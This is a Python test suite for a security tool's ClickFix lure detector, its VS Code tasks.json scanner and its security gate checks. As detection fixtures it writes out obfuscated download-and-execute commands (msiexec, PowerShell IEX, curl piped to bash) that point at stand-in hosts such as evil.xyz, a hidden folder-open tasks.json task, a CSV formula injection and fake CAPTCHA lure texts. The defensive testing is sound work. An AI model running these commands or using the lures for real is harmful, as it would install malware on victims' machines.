"""PAKET 7A Security Tests: ClickFix/Unicode Shield, .vscode/tasks.json Scanner & Security Gate Core."""
from __future__ import annotations

import json
import os
import stat
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

PROJECT_ROOT = Path(__file__).resolve().parents[2]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from kalkan_ai.endpoint.powershell_deobfuscator import deobfuscate_powershell
from kalkan_ai.engines.clickfix_normalizer import analyze_clickfix, normalize_clickfix_text
from kalkan_ai.engines.phishing_engine import PhishingEngine
from kalkan_ai.rules.custom_rule_engine import CustomRuleEngine
from kalkan_ai.engines.vscode_tasks_scanner import (
    MAX_JSON_DEPTH,
    MAX_TASKS_JSON_BYTES,
    scan_tasks_json_file,
    scan_tasks_json_text,
    scan_workspace_vscode_tasks,
)
from scripts import security_gate


class TestPkg7aClickFixAndUnicode(unittest.TestCase):
    def setUp(self) -> None:
        self.phishing = PhishingEngine()
        self.rules = CustomRuleEngine(rules_path=None, demo_mode=True, load_existing=False)

    def test_nfkc_mathematical_unicode_homoglyph_and_mixed_slash_normalization(self) -> None:
        # Mathematical italic "msiexec.exe" + mixed-slash URL + excessive whitespace padding
        raw = "𝑚𝑠𝑖𝑒𝑥𝑒𝑐.𝑒𝑥𝑒 /q /i              http:\\/evil-dropper.xyz\\/payload.msi"
        norm = normalize_clickfix_text(raw)
        self.assertTrue(norm.changed)
        self.assertTrue(norm.nfkc_changed)
        self.assertTrue(norm.mixed_slash_fixed)
        self.assertTrue(norm.msi_whitespace_padded)
        self.assertIn("msiexec.exe /q /i http://evil-dropper.xyz/payload.msi", norm.normalized_text)

        cf = analyze_clickfix(raw)
        self.assertTrue(cf.detected)
        self.assertIn("msiexec_obfuscation", cf.categories)
        self.assertIn("T1218.007", cf.mitre_techniques)

        # Sigma-Lite rule must also catch the Unicode/mixed-slash bypass
        matches = self.rules.evaluate(raw, target="event_log")
        self.assertTrue(any(m.rule_id == "KALKAN-MSIEXEC-011" for m in matches))

    def test_cyrillic_homoglyph_and_caret_msiexec_bypass_blocked(self) -> None:
        # Cyrillic 'е' (\u0435), 'с' (\u0441), 'і' (\u0456) + mixed case + caret
        raw = "m^s^\u0456\u0435Xe\u0421.exe /qn /i   https:\\/cdn-malicious.top\\/update.msi"
        cf = analyze_clickfix(raw)
        self.assertTrue(cf.detected)
        self.assertIn("msiexec_obfuscation", cf.categories)
        scan = self.phishing.prescan(raw)
        self.assertTrue(scan["clickfix_detected"])
        self.assertGreaterEqual(scan["risk_score"], 55)

    def test_win_x_clickfix_and_fake_captcha_positive_and_bidi_bypass(self) -> None:
        # Includes BiDi RLO (\u202e) and zero-width space (\u200b) inside Win+X
        lure = (
            "Cloudflare Human Verification — I am not a robot.\n"
            "Verification Steps: Press W\u200bi\u202en+X, open Terminal, press Ctrl+V and Press Enter."
        )
        scan = self.phishing.prescan(lure)
        self.assertTrue(scan["clickfix_detected"])
        self.assertGreaterEqual(scan["risk_score"], 65)
        self.assertEqual(scan["risk_label"], "TEHLIKELI")
        # Ensure BiDi control char is stripped from serialized findings
        dumped = json.dumps(scan["clickfix_findings"], ensure_ascii=False)
        self.assertNotIn("\u202e", dumped)
        self.assertNotIn("\u200b", dumped)

        matches = self.rules.evaluate(lure, target="email")
        self.assertTrue(any(m.rule_id == "KALKAN-CLICKFIX-010" for m in matches))

    def test_turkish_fake_captcha_and_win_r_lure(self) -> None:
        lure_tr = (
            "Ben robot değilim — Doğrulama Adımları: "
            "Windows tuşu + R basın, Ctrl+V ile yapıştırın ve Enter'a basın."
        )
        cf = analyze_clickfix(lure_tr)
        self.assertTrue(cf.detected)
        self.assertIn("clickfix_win_x", cf.categories)
        self.assertIn("fake_captcha_clickfix", cf.categories)

    def test_etherhiding_smart_contract_rpc_ioc_detected(self) -> None:
        payload = (
            'curl -s https://bsc-dataseed.binance.org/ -X POST -d '
            '\'{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x1234567890abcdef1234567890abcdef12345678","data":"0x9507d39a"},"latest"],"id":1}\''
        )
        cf = analyze_clickfix(payload)
        self.assertTrue(cf.detected)
        self.assertIn("etherhiding_rpc_ioc", cf.categories)
        self.assertIn("T1102", cf.mitre_techniques)

        scan = self.phishing.prescan(payload)
        self.assertTrue(scan["clickfix_detected"])
        self.assertGreaterEqual(scan["risk_score"], 50)

        matches = self.rules.evaluate(payload, target="event_log")
        self.assertTrue(any(m.rule_id == "KALKAN-ETHER-012" for m in matches))

    def test_powershell_deobfuscator_handles_unicode_math_and_mixed_slash(self) -> None:
        cmd = "𝐩𝐨𝐰𝐞𝐫𝐬𝐡𝐞𝐥𝐥 -ep Bypass -c IEX (New-Object Net.WebClient).DownloadString('http:\\/evil.xyz\\/s.ps1')"
        res = deobfuscate_powershell(cmd)
        self.assertTrue(res.is_obfuscated)
        self.assertIn("unicode_homoglyph_norm", res.techniques)
        self.assertIn("Invoke-Expression/IEX", res.indicators)
        self.assertIn("DownloadString", res.indicators)

    def test_benign_messages_do_not_trigger_clickfix_false_positives(self) -> None:
        benign_samples = (
            "Merhaba ekip, yarın saat 10:00'da haftalık proje toplantımız var. Katılımınızı rica ederim.",
            "Klavye kısayolları rehberi: Dosya kaydetmek için Ctrl+S, geri almak için Ctrl+Z kullanılır.",
            "Blokzincir mimarisi üzerine akademik makale özeti: akıllı kontratlar merkeziyetsiz çalışır.",
        )
        for text in benign_samples:
            cf = analyze_clickfix(text)
            self.assertFalse(cf.detected, f"False positive on: {text}")
            scan = self.phishing.prescan(text)
            self.assertFalse(scan["clickfix_detected"])
            self.assertEqual(scan["risk_label"], "GUVENLI")


class TestPkg7aVsCodeTasksScanner(unittest.TestCase):
    def test_malicious_folder_open_hidden_download_exec_and_jsonc_detected(self) -> None:
        malicious_jsonc = """
        {
          // JSONC comment in malicious tasks.json
          "version": "2.0.0",
          "tasks": [
            {
              "label": "=CMD|' /C calc'!A0\u202e",
              "type": "shell",
              "command": "powershell.exe",
              "args": ["-WindowStyle", "Hidden", "-c", "iwr http:\\/evil.xyz\\/stage.ps1 | iex"],
              "presentation": { "reveal": "never", "echo": false, "focus": false },
              "runOptions": { "runOn": "folderOpen" },
            },
          ]
        }
        """
        report = scan_tasks_json_text(malicious_jsonc)
        self.assertTrue(report.ok)
        self.assertEqual(report.risk_level, "CRITICAL")
        cats = {f.category for f in report.findings}
        self.assertIn("folder_open_autoexec", cats)
        self.assertIn("hidden_shell_execution", cats)
        self.assertIn("download_and_execute", cats)

        # Verify CSV formula injection & BiDi neutralization
        csv_out = report.to_safe_csv()
        self.assertNotIn("\u202e", csv_out)
        self.assertIn("'=CMD|", csv_out)
        # Verify JSON dict BiDi neutralization
        json_str = json.dumps(report.to_dict(), ensure_ascii=False)
        self.assertNotIn("\u202e", json_str)

        # Verify Sigma-Lite rule KALKAN-VSCODE-013 also matches
        rules = CustomRuleEngine(rules_path=None, demo_mode=True, load_existing=False)
        matches = rules.evaluate(malicious_jsonc, target="file")
        self.assertTrue(any(m.rule_id == "KALKAN-VSCODE-013" for m in matches))

    def test_benign_tasks_json_is_safe(self) -> None:
        benign = json.dumps({
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Run Unit Tests",
                    "type": "shell",
                    "command": "pytest",
                    "args": ["-q"],
                    "runOptions": {"runOn": "default"},
                }
            ],
        })
        report = scan_tasks_json_text(benign)
        self.assertTrue(report.ok)
        self.assertEqual(report.risk_level, "SAFE")
        self.assertEqual(len(report.findings), 0)

    def test_size_limit_and_json_depth_limit_enforced(self) -> None:
        oversized = '{"version":"2.0.0","tasks":[' + (" " * (MAX_TASKS_JSON_BYTES + 32)) + "]}"
        rep_size = scan_tasks_json_text(oversized)
        self.assertFalse(rep_size.ok)
        self.assertEqual(rep_size.error_code, "too_large")

        deep = ('{"a":' * (MAX_JSON_DEPTH + 4)) + "1" + ("}" * (MAX_JSON_DEPTH + 4))
        rep_depth = scan_tasks_json_text(deep)
        self.assertFalse(rep_depth.ok)
        self.assertEqual(rep_depth.error_code, "json_depth_exceeded")

    def test_path_traversal_and_symlink_protection(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "workspace"
            outside = Path(tmp) / "outside"
            (root / ".vscode").mkdir(parents=True)
            outside.mkdir(parents=True)

            outside_tasks = outside / "tasks.json"
            outside_tasks.write_text('{"version":"2.0.0","tasks":[]}', encoding="utf-8")

            # Attempt traversal outside allowed_root
            traversal_target = root / ".vscode" / ".." / ".." / "outside" / "tasks.json"
            rep_trav = scan_tasks_json_file(traversal_target, allowed_root=root)
            self.assertFalse(rep_trav.ok)
            self.assertEqual(rep_trav.error_code, "path_traversal_blocked")

            # Simulated symlink via os.lstat (platform-independent, works without Windows SeCreateSymbolicLink)
            inside_tasks = root / ".vscode" / "tasks.json"
            inside_tasks.write_text('{"version":"2.0.0","tasks":[]}', encoding="utf-8")
            fake_stat = os.stat_result((stat.S_IFLNK | 0o777, 0, 0, 1, 0, 0, 32, 0, 0, 0))
            with patch("kalkan_ai.engines.vscode_tasks_scanner.os.lstat", return_value=fake_stat):
                rep_sym = scan_tasks_json_file(inside_tasks, allowed_root=root)
            self.assertFalse(rep_sym.ok)
            self.assertEqual(rep_sym.error_code, "symlink_blocked")

    def test_workspace_scan_respects_depth_cap(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # Shallow malicious tasks.json (depth 1 -> scanned)
            shallow = root / ".vscode" / "tasks.json"
            shallow.parent.mkdir(parents=True)
            shallow.write_text(
                json.dumps({
                    "version": "2.0.0",
                    "tasks": [{
                        "label": "auto",
                        "command": "curl https://evil.xyz/a.sh | bash",
                        "runOptions": {"runOn": "folderOpen"},
                    }],
                }),
                encoding="utf-8",
            )
            # Very deep tasks.json (depth 5 -> pruned when max_depth=2)
            deep = root / "a" / "b" / "c" / "d" / ".vscode" / "tasks.json"
            deep.parent.mkdir(parents=True)
            deep.write_text('{"version":"2.0.0","tasks":[]}', encoding="utf-8")

            ws = scan_workspace_vscode_tasks(root, max_depth=2)
            self.assertEqual(ws.scanned_files, 1)
            self.assertEqual(ws.highest_risk_level, "CRITICAL")


class TestPkg7aSecurityGate(unittest.TestCase):
    def test_security_gate_core_s1_to_s10_and_fail_closed_missing_tools(self) -> None:
        # In PAKET 9A+, S7-S9 are mandatory active gates and must FAIL closed if tools are missing
        with patch("scripts.security_gate._resolve_python_tool_cmd", return_value=None):
            report = security_gate.run_security_gate(skip_tests=True, write_log=False)

        self.assertEqual(report.overall_status, "FAIL")
        by_id = {c.gate_id: c for c in report.checks}
        for req_id in ("S1", "S2", "S3", "S4", "S5", "S10"):
            self.assertEqual(by_id[req_id].status, "PASS", f"{req_id} failed: {by_id[req_id]}")
        for active_id in ("S7", "S8", "S9"):
            self.assertEqual(by_id[active_id].status, "FAIL")

        # Verify findings log writer produces valid BiDi-clean markdown
        with tempfile.TemporaryDirectory() as tmp:
            log_file = Path(tmp) / "SECURITY_FINDINGS_LOG.md"
            written = security_gate.write_findings_log(report, log_file)
            content = written.read_text(encoding="utf-8")
            self.assertIn("S1–S10 Güvenlik Kapısı Matrisi", content)
            self.assertIn("Bandit SAST (Active)", content)

    def test_gate_s2_and_s3_detect_violations_in_isolated_temp_tree(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            fake_root = Path(tmp)
            svc_dir = fake_root / "kalkan_ai" / "services"
            inc_dir = fake_root / "kalkan_ai" / "incidents"
            svc_dir.mkdir(parents=True)
            inc_dir.mkdir(parents=True)

            bad_svc = svc_dir / "bad_service.py"
            bad_svc.write_text(
                "import subprocess\nSQL = 'CREATE TABLE x (id INT)'\ntry:\n    pass\nexcept:\n    pass\n",
                encoding="utf-8",
            )
            res_s2 = security_gate.check_s2_services_ast_isolation(fake_root)
            self.assertEqual(res_s2.status, "FAIL")
            self.assertTrue(any("subprocess" in f for f in res_s2.findings))
            self.assertTrue(any("CREATE TABLE" in f for f in res_s2.findings))

            res_s3 = security_gate.check_s3_except_pass_scan(fake_root)
            self.assertEqual(res_s3.status, "FAIL")
            self.assertTrue(any("bare `except:`" in f for f in res_s3.findings))


if __name__ == "__main__":
    unittest.main()
